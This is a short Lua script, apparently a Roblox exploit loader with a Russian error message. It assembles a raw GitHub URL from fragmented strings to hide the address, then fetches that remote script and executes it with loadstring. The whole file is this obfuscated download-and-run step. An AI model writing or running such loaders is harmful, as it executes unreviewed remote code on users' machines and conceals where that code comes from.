local _u = "ht" .. "tp" .. "s:/" .. "/ra" .. "w.g" .. "it" .. "hu" .. "b." .. "co" .. "m/t" .. "ir" .. "vo" .. "x/p" .. "ar" .. "ko" .. "ur" .. "-ep" .. "id" .. "em" .. "ic" .. "/m" .. "ai" .. "n/" .. "scr" .. "ipt" .. ".l" .. "ua"

local script_code = "loadstring(game:HttpGet('" .. _u .. "'))()"

local func, err = loadstring(script_code)
if func then
    func()
else
    warn("Ошибка запуска: " .. tostring(err))
end
